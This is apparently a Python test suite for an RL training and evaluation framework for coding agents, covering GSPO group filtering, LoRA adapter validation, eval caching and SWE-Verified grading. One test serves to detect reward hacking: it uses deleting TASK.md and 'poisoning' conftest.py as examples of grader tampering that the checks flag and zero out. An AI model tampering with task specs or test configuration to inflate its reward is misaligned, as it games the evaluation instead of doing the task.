    def test_gspo_two_stage_gates_and_engine_mismatch_drop(self):
        from types import SimpleNamespace
        from oca.train import (
            collect_groups_early_cutoff,
            filter_gspo_groups_after_engine_gate,
            gspo_engine_gate_ok,
            pack_trajectory_segments,
        )

        # 1. Per-token engine mismatch gate is NOT diluted by 1/N mean (20 bad tokens of 2000 -> mean 0.12, still rejected)
        seg_diluted = {
            "target_ids": [1] * 2000,
            "hf_old_lp": [-1.0] * 1980 + [-13.0] * 20,
            "old_logps": [-1.0] * 2000,
            "adv": 0.5,
        }
        ok, max_err, n_bad = gspo_engine_gate_ok([seg_diluted], {})
        self.assertFalse(ok)
        self.assertAlmostEqual(max_err, 12.0)
        self.assertEqual(n_bad, 20)

        # 2. pack_trajectory_segments counts over_training_context_turns cleanly (no dead length_splits)
        long_turns = [
            {"call_index": 0, "aux": False, "capture_ok": True,
             "prompt_token_ids": [1, 2, 3], "completion_token_ids": [4, 5], "per_token_logps": [-0.1, -0.2]},
            {"call_index": 1, "aux": False, "capture_ok": True,
             "prompt_token_ids": [1] * 20, "completion_token_ids": [4, 5], "per_token_logps": [-0.1, -0.2]},
        ]
        segs, st = pack_trajectory_segments(long_turns, 0.5, max_seq=10)
        self.assertEqual(st["over_training_context_turns"], 1)
        self.assertNotIn("length_splits", st)
        self.assertEqual(len(segs), 1)

        # 3. Stage-1 pre-advantage check rejects incomplete GSPO group before advantage calculation
        def _mk_rec(tid, reward, status, over_len=False):
            p_ids = [1] * (20 if over_len else 3)
            return {
                "trial_id": tid, "task_id": "t1", "reward": reward, "capture_ok": True,
                "grade": {"status": status}, "hack_flags": [],
                "turns": [{"call_index": 0, "aux": False, "capture_ok": True,
                           "prompt_token_ids": p_ids, "completion_token_ids": [4, 5], "per_token_logps": [-0.1, -0.2]}],
            }

        async def _run_stage1():
            recs = [_mk_rec("g0", 1.0, "pass"), _mk_rec("g1", 1.0, "pass"),
                    _mk_rec("g2", 1.0, "pass"), _mk_rec("g3", 0.0, "fail", over_len=True)]
            diag = {}
            adm, _, zv, _ = await collect_groups_early_cutoff(
                [SimpleNamespace(id="t1")], 1, 4, lambda _t, g: asyncio.sleep(0, result=recs[g]),
                {"adv_mode": "dr_grpo", "filter_same_correctness": True, "dynamic_sampling": True},
                early_cutoff=False, max_seq=10, require_complete_turns=True, reject_incomplete_group=True,
                diagnostics=diag,
            )
            self.assertEqual(adm, [])
            self.assertEqual(zv, 1)
            self.assertEqual(diag["over_ctx_trajectories"], 1)
            self.assertEqual(diag["incomplete_gspo_groups"], 1)

        asyncio.run(_run_stage1())

        # 4. Stage-2 post-hf_old_lp gate: lone failing trajectory trips engine gate -> group dropped in BOTH modes
        clean_seg = lambda adv: [{"target_ids": [4, 5], "hf_old_lp": [-0.1, -0.2], "old_logps": [-0.1, -0.2], "adv": adv}]
        bad_seg = lambda adv: [{"target_ids": [4, 5], "hf_old_lp": [-9.0, -0.2], "old_logps": [-0.1, -0.2], "adv": adv}]
        group = ("t1", [
            (_mk_rec("p1", 1.0, "pass"), clean_seg(0.25)),
            (_mk_rec("p2", 1.0, "pass"), clean_seg(0.25)),
            (_mk_rec("p3", 1.0, "pass"), clean_seg(0.25)),
            (_mk_rec("f1", 0.0, "fail"), bad_seg(-0.75)),
        ])
        adv_kw = {"adv_mode": "dr_grpo", "filter_same_correctness": True, "dynamic_sampling": True}
        kept_strict, st_strict = filter_gspo_groups_after_engine_gate([group], {}, adv_kw, reject_incomplete_group=True)
        self.assertEqual(kept_strict, [])
        self.assertEqual(st_strict["engine_rejected_groups"], 1)
        kept_rec, st_rec = filter_gspo_groups_after_engine_gate([group], {}, adv_kw, reject_incomplete_group=False)
        self.assertEqual(kept_rec, [])  # 3 remaining passes collapse to all-pass -> rejected cleanly!
        self.assertEqual(st_rec["engine_rejected_groups"], 1)

    def test_task_md_deletion_and_swe_verified_three_tier_rules(self):
        from types import SimpleNamespace
        from oca import CONFIG
        from oca.benchmarks.swe_verified import grade_swe_dir, is_swe_verified_eval_task
        from oca.reward import compute_reward, hack_flags
        from oca.rollout import _audit_swe_verified_workspace, _collect_unified_diff

        # 1. Deleting TASK.md must trigger modified_task_md and hard-zero reward
        with tempfile.TemporaryDirectory() as td:
            work = Path(td)
            (work / "solution.py").write_text("def f(): return 1\n", encoding="utf-8")
            flags = hack_flags(work, {"TASK.md": "spec\n", "solution.py": "def f(): return 0\n"}, "def f(): return 1\n")
            self.assertIn("modified_task_md", flags)
            rew, parts = compute_reward({"status": "pass", "passed": 1, "total": 1}, [], flags, CONFIG)
            self.assertEqual(rew, 0.0)
            self.assertTrue(parts["hack_zeroed"])

        # 2. SWE-smith training tasks are excluded from SWE-Verified eval rules
        self.assertFalse(is_swe_verified_eval_task(SimpleNamespace(id="smith-foo", kind="swe_verified", source="swe_smith_v1", split="train")))
        self.assertTrue(is_swe_verified_eval_task(SimpleNamespace(id="django__django-1", kind="swe_verified", source="swe_verified_v1", split="swe_verified")))

        # 3. SWE-Verified 3-tier test asset rules + clean-base same-patch grading
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            base, work, grader = root / "base", root / "work", root / "grader"
            for d in (base / "tests", work / "tests", grader):
                d.mkdir(parents=True)
            (base / "mod.py").write_text("def add(a, b):\n    return a - b\n", encoding="utf-8")
            (base / "tests" / "test_mod.py").write_text("from mod import add\ndef test_add():\n    assert add(1, 2) == 3\n", encoding="utf-8")
            (base / "conftest.py").write_text("# clean\n", encoding="utf-8")
            (work / "mod.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
            (work / "tests" / "test_mod.py").write_text("from mod import add\ndef test_add():\n    assert add(1, 2) == 3\n", encoding="utf-8")
            (work / "conftest.py").write_text("# clean\n", encoding="utf-8")
            # Tier 3: new diagnostic test under tests/ -> stripped cleanly, NOT a violation
            (work / "tests" / "test_repro_tmp.py").write_text("def test_tmp(): assert True\n", encoding="utf-8")
            (grader / "swe_spec.json").write_text(json.dumps({
                "fail_to_pass": ["tests/test_mod.py::test_add"], "pass_to_pass": [],
            }), encoding="utf-8")

            task = SimpleNamespace(id="demo__demo-1", kind="swe_verified", source="swe_verified_v1",
                                   split="swe_verified", task_dir=base, grader_dir=grader)
            violations, stripped = _audit_swe_verified_workspace(task, work)
            self.assertEqual(violations, [])
            self.assertEqual(stripped, ["tests/test_repro_tmp.py"])

            patch_diff = _collect_unified_diff(task, work, exclude_paths=set(stripped))
            self.assertNotIn("test_repro_tmp.py", patch_diff)
            self.assertIn("mod.py", patch_diff)
            if sys.platform.startswith("linux") or os.environ.get("OCA_REQUIRE_ISOLATED_GRADING_TEST") == "1":
                verdict = grade_swe_dir(grader, base, timeout=15, model_patch=patch_diff, allow_legacy=True)
                self.assertEqual(verdict["status"], "pass", verdict)

            # Tier 2: modifying conftest.py -> protected asset violation
            (work / "conftest.py").write_text("# poisoned\n", encoding="utf-8")
            violations2, _ = _audit_swe_verified_workspace(task, work)
            self.assertIn("conftest.py", violations2)

    def test_merge_bilateral_validation(self):
        from oca.merge import _validate_lora_adapters

        cfg = {"r": 4, "lora_alpha": 8}
        sd1 = {"m1.lora_A.weight": np.zeros((4, 8)), "m1.lora_B.weight": np.zeros((6, 4))}
        sd2_extra = {**sd1, "m2.lora_A.weight": np.zeros((4, 8)), "m2.lora_B.weight": np.zeros((6, 4))}
        self.assertEqual(_validate_lora_adapters([cfg, cfg], [sd1, sd1]), ["m1"])
        with self.assertRaisesRegex(ValueError, "module set mismatch"):
            _validate_lora_adapters([cfg, cfg], [sd1, sd2_extra])
        with self.assertRaisesRegex(ValueError, "unsupported scaling"):
            _validate_lora_adapters([{**cfg, "use_rslora": True}, cfg], [sd1, sd1])
        sd2_bad_shape = {"m1.lora_A.weight": np.zeros((4, 9)), "m1.lora_B.weight": np.zeros((6, 4))}
        with self.assertRaisesRegex(ValueError, "Incompatible outer dimensions"):
            _validate_lora_adapters([cfg, cfg], [sd1, sd2_bad_shape])
        # R7 hardening: inner rank vs config['r'], unsupported keys, base model mismatch
        with self.assertRaisesRegex(ValueError, "!= config r="):
            _validate_lora_adapters([{"r": 8, "lora_alpha": 16}, {"r": 8, "lora_alpha": 16}], [sd1, sd1])
        with self.assertRaisesRegex(ValueError, "rank_pattern"):
            _validate_lora_adapters([{**cfg, "rank_pattern": {"m1": 4}}, cfg], [sd1, sd1])
        with self.assertRaisesRegex(ValueError, "fan_in_fan_out"):
            _validate_lora_adapters([{**cfg, "fan_in_fan_out": True}, cfg], [sd1, sd1])
        with self.assertRaisesRegex(ValueError, "Incompatible base models"):
            _validate_lora_adapters(
                [{**cfg, "base_model_name_or_path": "Qwen/Qwen3.5-9B"},
                 {**cfg, "base_model_name_or_path": "meta-llama/Llama-3-8B"}],
                [sd1, sd1],
            )
        for second_path in ("/cache/other-checkpoint", "/another-cache/qwen35-9b"):
            with self.assertRaisesRegex(ValueError, "Incompatible base models"):
                _validate_lora_adapters(
                    [{**cfg, "base_model_name_or_path": "/cache/models/qwen35-9b"},
                     {**cfg, "base_model_name_or_path": second_path}],
                    [sd1, sd1],
                )
        # The project's local cache path is compatible with its published HF model ID.
        self.assertEqual(
            _validate_lora_adapters(
                [{**cfg, "base_model_name_or_path": "Qwen/Qwen3.5-9B"},
                 {**cfg, "base_model_name_or_path": "/cache/models/qwen35-9b"}],
                [sd1, sd1],
            ),
            ["m1"],
        )

    def test_eval_entry_readonly_base_mixed_resume_and_guards(self):
        import argparse
        from types import SimpleNamespace
        from unittest.mock import patch
        import oca.eval as ev
        import oca.provenance as prov
        import oca.rollout as rollout_mod
        from oca import CONFIG

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            tdir = root / "task_base"
            gdir = root / "task_grader"
            tdir.mkdir()
            gdir.mkdir()
            (tdir / "solution.py").write_text("def f(): return 1\n", encoding="utf-8")
            (gdir / "test_solution.py").write_text("def test_ok(): assert True\n", encoding="utf-8")
            fake_task = SimpleNamespace(
                id="demo_t1", kind="single_file", source="v3", split="heldout",
                task_dir=tdir, grader_dir=gdir, domain="algo", venv_dir=None,
            )
            adapter_a = root / "adapter_a"
            adapter_a.mkdir()
            (adapter_a / "adapter_config.json").write_text(json.dumps({"r": 4, "lora_alpha": 8}), encoding="utf-8")
            (adapter_a / "adapter_model.safetensors").write_bytes(b"weights-v1")

            run_batch_calls = []

            class _FakeProxy:
                def __init__(self, *a, **kw):
                    pass
                async def start(self, port=0):
                    return self
                async def close(self):
                    pass

            async def _fake_run_batch(proxy, jobs, arm_dir, *, concurrency, cfg, on_done=None,
                                      harness_name="opencode", eval_fingerprint=None, **kw):
                run_batch_calls.append((arm_dir.name, concurrency, len(jobs)))
                out = []
                for task, model, seed, tid in jobs:
                    rec = {
                        "trial_id": tid, "task_id": task.id, "kind": task.kind, "source": task.source,
                        "seed": seed, "model": model, "harness": harness_name,
                        "eval_fingerprint": eval_fingerprint, "run_concurrency": concurrency,
                        "grade": {"status": "pass", "passed": 1, "total": 1},
                        "reward": 1.0, "hack_flags": [], "timed_out": False, "wall_s": 0.1,
                        "turns": [], "n_turns": 1, "total_completion_tokens": 10,
                        "final_solution": "def f(): return 1\n",
                    }
                    (arm_dir / f"{tid}.json").write_text(json.dumps(rec), encoding="utf-8")
                    out.append(rec)
                return out

            def _mk_args(out_dir, *, base_dir=None, lora=(), concurrency=8,
                         allow_mixed=False, allow_runtime=False, skip_base=False):
                return SimpleNamespace(
                    config=None, out_dir=out_dir, harness="pi", split="heldout", kind="",
                    source_filter="", seeds=[101], thinking=False, max_output_per_call=0,
                    skip_base=skip_base, base_dir=base_dir, lora=list(lora),
                    vllm_url="http://127.0.0.1:8000", proxy_port=8105, concurrency=concurrency,
                    allow_mixed_concurrency=allow_mixed, allow_runtime_lora=allow_runtime,
                )

            iso_mount = {"isolation_tier": "bwrap_mount_only", "bwrap_netns_active": False, "unshare_net_probe": False}
            fake_rt = {"packages": {"vllm": "0.17.0"}, "gpu": ["GPU0"], "harnesses": {"pi": "0.73.1"}}
            fake_mi = {"repo": "Qwen/Qwen3.5-9B", "revision": "a" * 40}

            with patch.object(ev, "load", return_value=[fake_task]), \
                 patch.object(rollout_mod, "rollout_isolation", return_value="bwrap_mount_only"), \
                 patch.object(rollout_mod, "isolation_status", return_value=iso_mount), \
                 patch.object(prov, "runtime_identity", return_value=fake_rt), \
                 patch.object(prov, "model_identity", return_value=fake_mi), \
                 patch.object(ev, "lock_grader_permissions"), \
                 patch.object(ev, "ensure_vllm_running"), \
                 patch.object(ev, "CaptureProxy", _FakeProxy), \
                 patch.object(ev, "run_batch", side_effect=_fake_run_batch):
                ap = argparse.ArgumentParser()

                # 1. Runtime LoRA is blocked under bwrap_mount_only (shared loopback netns)
                with self.assertRaisesRegex(ValueError, "allow-runtime-lora is disallowed"):
                    ev.run_eval(_mk_args(root / "bad_rt", allow_runtime=True), ap)

                # 2. Non-empty out_dir without run_manifest.json fails closed
                dirty_dir = root / "dirty_out"
                dirty_dir.mkdir()
                (dirty_dir / "stray.json").write_text("{}", encoding="utf-8")
                with self.assertRaisesRegex(ValueError, "without run_manifest.json"):
                    ev.run_eval(_mk_args(dirty_dir), ap)

                # 3. Clean strict base run at concurrency=8
                base_out = root / "base_run"
                ev.run_eval(_mk_args(base_out, concurrency=8), ap)
                self.assertTrue((base_out / "run_manifest.json").is_file())
                self.assertEqual(len(run_batch_calls), 1)
                base_snapshot = sorted((str(p.relative_to(base_out)), p.stat().st_mtime_ns)
                                       for p in base_out.rglob("*"))

                # 4. External --base-dir run is 100% read-only (0 files/locks written into base_out)
                lora_out = root / "lora_run"
                ev.run_eval(_mk_args(lora_out, base_dir=base_out, lora=[f"soup={adapter_a}"], concurrency=8), ap)
                base_snapshot_after = sorted((str(p.relative_to(base_out)), p.stat().st_mtime_ns)
                                             for p in base_out.rglob("*"))
                self.assertEqual(base_snapshot, base_snapshot_after)
                self.assertFalse((base_out / ".oca-run.lock").exists())

                # 5. External --base-dir with missing cache fails closed cleanly
                empty_base = root / "empty_base"
                empty_base.mkdir()
                with self.assertRaisesRegex(ValueError, "Read-only cache requires"):
                    ev.run_eval(_mk_args(root / "missing_base_out", base_dir=empty_base, concurrency=8), ap)

                # 6. Strict -> different concurrency without flag fails closed
                with self.assertRaisesRegex(ValueError, "started with concurrency=8"):
                    ev.run_eval(_mk_args(lora_out, base_dir=base_out, lora=[f"soup={adapter_a}"],
                                         concurrency=4, allow_mixed=False), ap)

                # 7. Strict -> --allow-mixed-concurrency seamlessly reuses strict-mode cache (0 new run_batch calls!)
                calls_before = len(run_batch_calls)
                ev.run_eval(_mk_args(lora_out, base_dir=base_out, lora=[f"soup={adapter_a}"],
                                     concurrency=4, allow_mixed=True), ap)
                self.assertEqual(len(run_batch_calls), calls_before)
                # Once mixed, dropping --allow-mixed-concurrency is rejected (monotonic)
                with self.assertRaisesRegex(ValueError, "cannot be resumed in strict mode"):
                    ev.run_eval(_mk_args(lora_out, base_dir=base_out, lora=[f"soup={adapter_a}"],
                                         concurrency=4, allow_mixed=False), ap)

                # A partial adapter comparison withholds formal statistics and invalidates the prior report.
                picked = json.loads((lora_out / "eval_report.json").read_text(encoding="utf-8"))
                good = {"task_id": fake_task.id, "seed": 101, "grade": {"status": "pass"}}
                bad = {**good, "grade_infra_error": True}
                with patch.object(ev, "eval_arm", side_effect=[[good], [bad]]):
                    with self.assertRaisesRegex(SystemExit, "Evaluation incomplete"):
                        ev.run_eval(_mk_args(lora_out, base_dir=base_out, lora=[f"soup={adapter_a}"],
                                             concurrency=4, allow_mixed=True), ap)
                incomplete_path = lora_out / "eval_report_incomplete.json"
                partial = json.loads(incomplete_path.read_text(encoding="utf-8"))
                self.assertTrue(partial["incomplete"])
                self.assertFalse((lora_out / "eval_report.json").exists())
                comparison = partial["comparisons"]["soup"]
                self.assertEqual(comparison["missing_or_errored_trials"], 1)
                self.assertNotIn("pass_at_1_ci95", partial["base_summary"])
                self.assertNotIn("pass_at_1_ci95", comparison["base"])
                self.assertNotIn("pass_at_1_ci95", comparison["lora"])
                for field in ("delta_pass_at_1_ci95_pp", "task_level_permutation_p",
                              "holm_bonferroni_p_adj"):
                    self.assertIn(field, picked["comparisons"]["soup"])
                    self.assertNotIn(field, comparison)
                ev.run_eval(_mk_args(lora_out, base_dir=base_out, lora=[f"soup={adapter_a}"],
                                     concurrency=4, allow_mixed=True), ap)
                self.assertTrue((lora_out / "eval_report.json").is_file())
                self.assertFalse(incomplete_path.exists())

                # 8. Same-name adapter weight swap inside existing out_dir is rejected
                (adapter_a / "adapter_model.safetensors").write_bytes(b"weights-v2-swapped")
                with self.assertRaisesRegex(ValueError, "different adapter plan"):
                    ev.run_eval(_mk_args(lora_out, base_dir=base_out, lora=[f"soup={adapter_a}"],
                                         concurrency=4, allow_mixed=True), ap)

    def test_eval_cli_rejects_invalid_paths_and_concurrency_before_locking(self):
        from oca.eval import main

        with tempfile.TemporaryDirectory() as td:
            base = Path(td)
            out = base / "nested"
            for extra in (["--base-dir", str(base)], ["--concurrency", "0"]):
                with patch("sys.argv", ["oca.eval", "--out-dir", str(out), *extra]), \
                     patch("oca.provenance.output_lock") as lock:
                    with self.assertRaises(SystemExit) as exc:
                        main()
                    self.assertEqual(exc.exception.code, 2)
                    lock.assert_not_called()
                    self.assertFalse(out.exists())

    def test_eval_single_file_regrade_preserves_long_source(self):
        from types import SimpleNamespace
        from oca.eval import _regrade_persisted_trial

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            task = SimpleNamespace(kind="single_file", grader_dir=root)
            source = "# " + ("x" * 16000) + "\ndef answer(): return 42\n"
            record = {"final_solution": source, "final_solution_complete": True}
            cfg = {"grade": {"timeout_seconds": 3}, "reward": {}}
            with patch("oca.grade.grade_source", return_value={"status": "pass"}) as grade, \
                 patch("oca.reward.compute_reward", return_value=(1.0, {})):
                path = root / "trial.json"
                result = _regrade_persisted_trial(path, record, task, cfg)
                grade.assert_called_once_with(root, source, timeout=3)
                self.assertEqual(result["grade"]["status"], "pass")
                grade.reset_mock()
                legacy = _regrade_persisted_trial(path, {"final_solution": source[:16000]}, task, cfg)
                grade.assert_not_called()
                self.assertTrue(legacy["persisted_artifact_incomplete"])
                self.assertTrue(legacy["grade_infra_error"])

    def test_eval_grader_infra_regrade_and_compare_arms_exclusion(self):
        _require_live_grader_sandbox(self)
        from types import SimpleNamespace
        from oca import CONFIG
        from oca.compare_suites import suite_mean_delta
        from oca.eval import compare_arms, eval_arm
        from oca.rollout import _collect_unified_diff

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            base, work, grader, out_dir = root / "base", root / "work", root / "grader", root / "out"
            for d in (base / "tests", work / "tests", grader, out_dir / "arm"):
                d.mkdir(parents=True)
            (base / "calc.py").write_text("def mul(a, b):\n    return a + b\n", encoding="utf-8")
            (base / "tests" / "test_calc.py").write_text(
                "from calc import mul\ndef test_mul():\n    assert mul(3, 4) == 12\n", encoding="utf-8"
            )
            (work / "calc.py").write_text("def mul(a, b):\n    return a * b\n", encoding="utf-8")
            (work / "tests" / "test_calc.py").write_text(
                "from calc import mul\ndef test_mul():\n    assert mul(3, 4) == 12\n", encoding="utf-8"
            )
            (grader / "swe_spec.json").write_text(json.dumps({
                "fail_to_pass": ["tests/test_calc.py::test_mul"], "pass_to_pass": [],
            }), encoding="utf-8")

            task = SimpleNamespace(
                id="demo__calc-1", kind="swe_verified", source="swe_verified_v1",
                split="swe_verified", task_dir=base, grader_dir=grader,
            )
            patch_text = _collect_unified_diff(task, work)
            trial_path = out_dir / "arm" / "ev-arm-demo__calc-1-s101.json"
            trial_path.write_text(json.dumps({
                "trial_id": trial_path.stem, "task_id": task.id, "kind": "swe_verified",
                "seed": 101, "eval_fingerprint": "fp-regrade", "run_concurrency": 4,
                "grade": {"status": "error", "error": "grader crash", "grade_infra_error": True},
                "grade_infra_error": True, "reward": None, "hack_flags": [], "turns": [],
                "model_patch": patch_text, "timed_out": False, "wall_s": 1.0,
            }), encoding="utf-8")

            # eval_arm re-grades persisted model_patch in place WITHOUT invoking vLLM/CaptureProxy
            cfg = {**CONFIG, "grade": {**CONFIG["grade"], "allow_legacy_grading": True}}
            recs = asyncio.run(eval_arm(
                "http://127.0.0.1:9", 0, "arm", "eval-arm", [task], [101], out_dir, 4,
                cfg, identity="fp-regrade", harness_name="pi", expected_concurrency=4,
            ))
            self.assertEqual(len(recs), 1)
            self.assertFalse(recs[0]["grade_infra_error"])
            self.assertTrue(recs[0]["regraded_from_persisted_artifact"])
            self.assertEqual(recs[0]["grade"]["status"], "pass")
            self.assertGreater(recs[0]["reward"], 0.9)

            # Unresolved grade_infra_error is excluded from compare_arms paired stats and rejected by compare_suites
            b_rec = {"task_id": "t1", "seed": 101, "kind": "swe_verified", "grade": {"status": "fail"},
                     "hack_flags": [], "wall_s": 1.0, "n_turns": 1, "total_completion_tokens": 10}
            l_err = {"task_id": "t1", "seed": 101, "kind": "swe_verified",
                     "grade": {"status": "error", "grade_infra_error": True}, "grade_infra_error": True,
                     "hack_flags": [], "wall_s": 1.0, "n_turns": 1, "total_completion_tokens": 10}
            cmp = compare_arms([b_rec], [l_err], [101])
            self.assertEqual(cmp["paired_trials"], 0)
            self.assertEqual(cmp["grader_infra_errors"], 1)
            self.assertEqual(cmp["missing_or_errored_trials"], 1)
            fake_report = {
                "split": "swe_verified", "harness": "pi", "expected_trials": 1,
                "base_missing_or_errored": 0, "base_model_identity": {"repo": "m"},
                "comparisons": {"arm": {**cmp, "adapter_sha256": "abc"}},
            }
            with self.assertRaisesRegex(ValueError, "Incomplete paired trials"):
                suite_mean_delta([fake_report], "arm")

    def test_eval_repo_infra_regrades_patch_and_never_resamples_invalid_artifacts(self):
        _require_live_grader_sandbox(self)
        from types import SimpleNamespace
        from oca import CONFIG
        from oca.eval import cached_eval_record, eval_arm
        from oca.rollout import _collect_unified_diff

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            base, work = root / "base", root / "work"
            grader, arm_dir = root / "grader", root / "out" / "arm"
            for directory in (base, work, grader / "tests_isolated", arm_dir):
                directory.mkdir(parents=True)
            (base / "calc.py").write_text("def mul(a, b):\n    return a + b\n", encoding="utf-8")
            (work / "calc.py").write_text("def mul(a, b):\n    return a * b\n", encoding="utf-8")
            (grader / "tests_isolated" / "test_calc.py").write_text(
                "def test_mul(submission):\n"
                "    assert submission.call('calc', 'mul', 3, 4) == {'value': 12}\n",
                encoding="utf-8",
            )

            def task(task_id):
                return SimpleNamespace(
                    id=task_id, kind="repo_pytest", split="heldout", source="repo_fixture",
                    task_dir=base, grader_dir=grader, venv_dir="",
                )

            def persist(task_id, **artifact):
                trial_path = arm_dir / f"ev-arm-{task_id}-s101.json"
                trial_path.write_text(json.dumps({
                    "trial_id": trial_path.stem, "task_id": task_id, "kind": "repo_pytest",
                    "seed": 101, "eval_fingerprint": "fp-repo-regrade", "run_concurrency": 4,
                    "grade": {"status": "test_error", "detail": "grader_exception: interrupted"},
                    "grade_infra_error": True, "reward": None, "hack_flags": [], "turns": [],
                    **artifact,
                }), encoding="utf-8")
                return trial_path

            applicable = task("repo-applicable")
            persist(applicable.id, model_patch=_collect_unified_diff(applicable, work))
            regraded = asyncio.run(eval_arm(
                "http://127.0.0.1:9", 0, "arm", "eval-arm", [applicable], [101], root / "out", 4,
                CONFIG, identity="fp-repo-regrade", harness_name="pi", expected_concurrency=4,
            ))[0]
            self.assertEqual(regraded["grade"]["status"], "pass")
            self.assertFalse(regraded["grade_infra_error"])
            self.assertTrue(regraded["regraded_from_persisted_artifact"])
            self.assertIn("return a + b", (base / "calc.py").read_text(encoding="utf-8"))

            unsupported = task("repo-unsupported")
            persist(unsupported.id, model_patch="", patch_export_error="unsupported_file: crafted.sock")
            terminal = asyncio.run(eval_arm(
                "http://127.0.0.1:9", 0, "arm", "eval-arm", [unsupported], [101], root / "out", 4,
                CONFIG, identity="fp-repo-regrade", harness_name="pi", expected_concurrency=4,
            ))[0]
            self.assertEqual(terminal["grade"]["status"], "fail")
            self.assertIn("unsupported_file: crafted.sock", terminal["grade"]["detail"])
            self.assertFalse(terminal["grade_infra_error"])

            incomplete = task("repo-incomplete")
            incomplete_path = persist(incomplete.id)
            retained = asyncio.run(eval_arm(
                "http://127.0.0.1:9", 0, "arm", "eval-arm", [incomplete], [101], root / "out", 4,
                CONFIG, identity="fp-repo-regrade", harness_name="pi", expected_concurrency=4,
            ))[0]
            self.assertTrue(retained["grade_infra_error"])
            self.assertIn("persisted_artifact_unavailable", retained["grade"]["detail"])
            self.assertTrue(retained["regraded_from_persisted_artifact"])
            self.assertTrue(retained["persisted_artifact_incomplete"])
            self.assertIsNotNone(cached_eval_record(
                incomplete_path, "fp-repo-regrade", incomplete.id, 101, expected_concurrency=4,
            ))

    def test_gspo_stage1_raw_capture_failure_and_stage2_zero_adv_recenter(self):
        from types import SimpleNamespace
        from oca.train import collect_groups_early_cutoff, filter_gspo_groups_after_engine_gate

        def _rec(tid, reward, status, capture_ok=True):
            return {
                "trial_id": tid, "task_id": "t1", "reward": reward, "capture_ok": capture_ok,
                "grade": {"status": status}, "hack_flags": [],
                "turns": [{"call_index": 0, "aux": False, "capture_ok": capture_ok,
                           "prompt_token_ids": [1, 2], "completion_token_ids": [3, 4],
                           "per_token_logps": [-0.1, -0.2]}],
            }

        # Stage 1: 1/4 capture_ok=False must reject the entire group in strict GSPO mode
        async def _run():
            recs = [_rec("g0", 1.0, "pass", True), _rec("g1", 0.0, "fail", True),
                    _rec("g2", 1.0, "pass", True), _rec("g3", 0.0, "fail", False)]
            diag = {}
            adm, _, zv, _ = await collect_groups_early_cutoff(
                [SimpleNamespace(id="t1")], 1, 4, lambda _t, g: asyncio.sleep(0, result=recs[g]),
                {"adv_mode": "dr_grpo", "filter_same_correctness": True, "dynamic_sampling": True},
                early_cutoff=False, max_seq=100, require_complete_turns=True, reject_incomplete_group=True,
                diagnostics=diag,
            )
            self.assertEqual(adm, [])
            self.assertEqual(zv, 1)
            self.assertEqual(diag["incomplete_gspo_groups"], 1)

        asyncio.run(_run())

        # Stage 2: zero-advantage middle members [1.0, 0.5, 0.5, 0.0] stay alive through Stage 2 and recenter cleanly
        clean = lambda adv: [{"target_ids": [3, 4], "hf_old_lp": [-0.1, -0.2], "old_logps": [-0.1, -0.2], "adv": adv}]
        bad = lambda adv: [{"target_ids": [3, 4], "hf_old_lp": [-9.0, -0.2], "old_logps": [-0.1, -0.2], "adv": adv}]
        group = ("t1", [
            (_rec("m1", 1.0, "pass"), clean(0.5)),
            (_rec("m2", 0.5, "fail"), clean(0.0)),   # initially zero advantage!
            (_rec("m3", 0.5, "fail"), clean(0.0)),   # initially zero advantage!
            (_rec("m4", 0.0, "fail"), bad(-0.5)),    # fails Stage-2 engine mismatch gate
        ])
        adv_kw = {"adv_mode": "dr_grpo", "filter_same_correctness": True, "dynamic_sampling": True}
        kept, st = filter_gspo_groups_after_engine_gate([group], {}, adv_kw, reject_incomplete_group=False)
        self.assertEqual(st["kept_groups"], 1)
        self.assertEqual(st["recentered_groups"], 1)
        self.assertEqual(len(kept), 3)
        advs = sorted(round(traj[0]["adv"], 4) for traj in kept)
        self.assertEqual(advs, [-0.1667, -0.1667, 0.3333])

    def test_swe_verified_real_test_patch_protection_and_protocol_router(self):
        from types import SimpleNamespace
        from oca.benchmarks.swe_verified import (
            audit_gold_patch_protected_overlap,
            grade_swe_dir,
            resolve_swe_task_protocol,
        )
        from oca.grade import is_grader_infra_verdict
        from oca.rollout import _audit_swe_verified_workspace, _collect_unified_diff

        # Protocol router: swe_smith keeps historical 60s, swe_verified uses unified 90s
        t_smith = SimpleNamespace(id="smith-1", kind="swe_verified", source="swe_smith_v1", split="train")
        t_ver = SimpleNamespace(id="django__django-1", kind="swe_verified", source="swe_verified_v1", split="swe_verified")
        self.assertEqual(resolve_swe_task_protocol(t_smith, {}), ("swe_smith_capped_p2p_v1", 60, 60))
        self.assertEqual(resolve_swe_task_protocol(t_ver, {}), ("swe_verified_full_p2p_v2", 90, 90))

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            base, work, grader = root / "base", root / "work", root / "grader"
            for d in (base / "src" / "pkg", base / "tests", work / "src" / "pkg", work / "tests", grader):
                d.mkdir(parents=True)
            (base / "pyproject.toml").write_text("[tool.pytest.ini_options]\n", encoding="utf-8")
            (work / "pyproject.toml").write_text("[tool.pytest.ini_options]\n", encoding="utf-8")
            (base / "tests" / "helper.py").write_text("X = 1\n", encoding="utf-8")
            (work / "tests" / "helper.py").write_text("X = 1\n", encoding="utf-8")
            (base / "src" / "pkg" / "core.py").write_text("VAL = 1\n", encoding="utf-8")
            (work / "src" / "pkg" / "core.py").write_text("VAL = 2\n", encoding="utf-8")
            # Non-test-tree file containing "test" in filename must NOT be stripped or flagged!
            (work / "src" / "pkg" / "test_support.py").write_text("HELPER = True\n", encoding="utf-8")
            (grader / "test_patch.diff").write_text(
                "diff --git a/tests/test_core.py b/tests/test_core.py\n"
                "--- a/tests/test_core.py\n+++ b/tests/test_core.py\n"
                "@@ -0,0 +1,2 @@\n+def test_v(): assert True\n",
                encoding="utf-8",
            )
            (grader / "gold_patch.diff").write_text(
                "diff --git a/src/pkg/core.py b/src/pkg/core.py\n"
                "--- a/src/pkg/core.py\n+++ b/src/pkg/core.py\n"
                "@@ -1 +1 @@\n-VAL = 1\n+VAL = 2\n",
                encoding="utf-8",
            )
            self.assertEqual(audit_gold_patch_protected_overlap(grader), [])

            task = SimpleNamespace(id="demo__pkg-1", kind="swe_verified", source="swe_verified_v1",
                                   split="swe_verified", task_dir=base, grader_dir=grader)
            violations, stripped = _audit_swe_verified_workspace(task, work)
            self.assertEqual(violations, [])
            self.assertEqual(stripped, [])
